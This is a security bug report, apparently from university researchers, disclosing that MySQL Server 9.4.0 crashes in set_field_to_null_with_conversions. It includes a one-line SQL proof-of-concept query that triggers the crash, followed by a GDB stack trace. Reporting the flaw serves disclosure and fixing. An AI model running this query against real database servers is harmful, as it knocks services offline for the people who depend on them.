Hi, I found a potential security bug recently in the latest release version of MySQL server which crashes the server. The detail is as follow.

Description:

MySQL server 9.4.0 crashes at set_field_to_null_with_conversions

Server Version:
MySQL Server 9.4.0 (docker)
docker.io/library/mysql:9.4.0
sha256:90a3b642725710b3a8093cd1bdd678f7c618aa38ea33afd4d5e5fca21c0b88b0

Reported by:
Jingzhou Fu in WingTecher Lab of Tsinghua University
Zhiyong Wu in WingTecher Lab of Tsinghua University
Jie Liang in WingTecher Lab of Tsinghua University and Beihang University (email: liangjie.mailbox.cn@gmail.com)
Qifan Liu in WingTecher Lab of Tsinghua University and Beihang University (email: imchifan@buaa.edu.cn)

OS version and name:
Ubuntu 20.04.2 LTS (Focal Fossa)
Linux 5.4.195-1-pve #1 SMP PVE 5.4.195-1 (Wed, 13 Jul 2022 13:19:46 +0200) x86_64 x86_64 x86_64 GNU/Linux

PoC:
SELECT (WITH x(x) AS (SELECT 1 UNION SELECT 1) SELECT AVG(10) OVER (ROWS BETWEEN 1 PRECEDING AND 1 PRECEDING) IN (SELECT NTH_VALUE(x, 2) OVER () UNION SELECT x) FROM x);

GDB Trace:
```
#0  0x0000000000df5b50 in set_field_to_null_with_conversions(Field*, bool) ()
#1  0x0000000000b361a5 in copy_funcs(Temp_table_param*, THD const*, Copy_func_type) ()
#2  0x00000000010fc82b in (anonymous namespace)::MaterializeIterator<(anonymous namespace)::DummyIteratorProfiler>::MaterializeOperand(materialize_iterator::Operand const&, unsigned long long*) ()
#3  0x00000000010fd629 in (anonymous namespace)::MaterializeIterator<(anonymous namespace)::DummyIteratorProfiler>::Init() ()
#4  0x000000000109cbfa in LimitOffsetIterator::Init() ()
#5  0x0000000000c63f87 in Query_expression::ExecuteIteratorQuery(THD*) ()
#6  0x0000000000c643aa in Query_expression::execute(THD*) ()
#7  0x0000000000f10e3f in Item_subselect::exec(THD*) ()
#8  0x0000000000efb29d in Item_in_subselect::val_bool_naked() ()
#9  0x0000000000e5d2f8 in Item_in_optimizer::val_int() ()
#10 0x0000000000e60f84 in Item::save_in_field_inner(Field*, bool) ()
#11 0x0000000000b361a5 in copy_funcs(Temp_table_param*, THD const*, Copy_func_type) ()
#12 0x00000000010e8c39 in BufferingWindowIterator::ReadBufferedRow(bool) ()
#13 0x00000000010e9dfe in BufferingWindowIterator::Read() ()
#14 0x0000000000c64000 in Query_expression::ExecuteIteratorQuery(THD*) ()
#15 0x0000000000c643aa in Query_expression::execute(THD*) ()
#16 0x0000000000f10e3f in Item_subselect::exec(THD*) ()
#17 0x0000000000ef1edf in Item_singlerow_subselect::val_int() ()
#18 0x0000000000e38a9f in Item::send(Protocol*, String*) ()
#19 0x0000000000af9772 in THD::send_result_set_row(mem_root_deque<Item*> const&) ()
#20 0x0000000001026b53 in Query_result_send::send_data(THD*, mem_root_deque<Item*> const&) ()
#21 0x0000000000c63fe3 in Query_expression::ExecuteIteratorQuery(THD*) ()
#22 0x0000000000c643aa in Query_expression::execute(THD*) ()
#23 0x0000000000bf5f53 in Sql_cmd_dml::execute_inner(THD*) ()
#24 0x0000000000bf475f in Sql_cmd_dml::execute(THD*) ()
#25 0x0000000000baf70a in mysql_execute_command(THD*, bool) ()
#26 0x0000000000bb32ef in dispatch_sql_command(THD*, Parser_state*, bool) ()
#27 0x0000000000bb541a in dispatch_command(THD*, COM_DATA const*, enum_server_command) ()
#28 0x0000000000bb61c9 in do_command(THD*) ()
#29 0x0000000000ced6ef in handle_connection ()
#30 0x0000000001df4532 in pfs_spawn_thread ()
#31 0x00007ebe237101aa in start_thread () from target:/lib64/libc.so.6
#32 0x00007ebe237945b4 in clone () from target:/lib64/libc.so.6
```
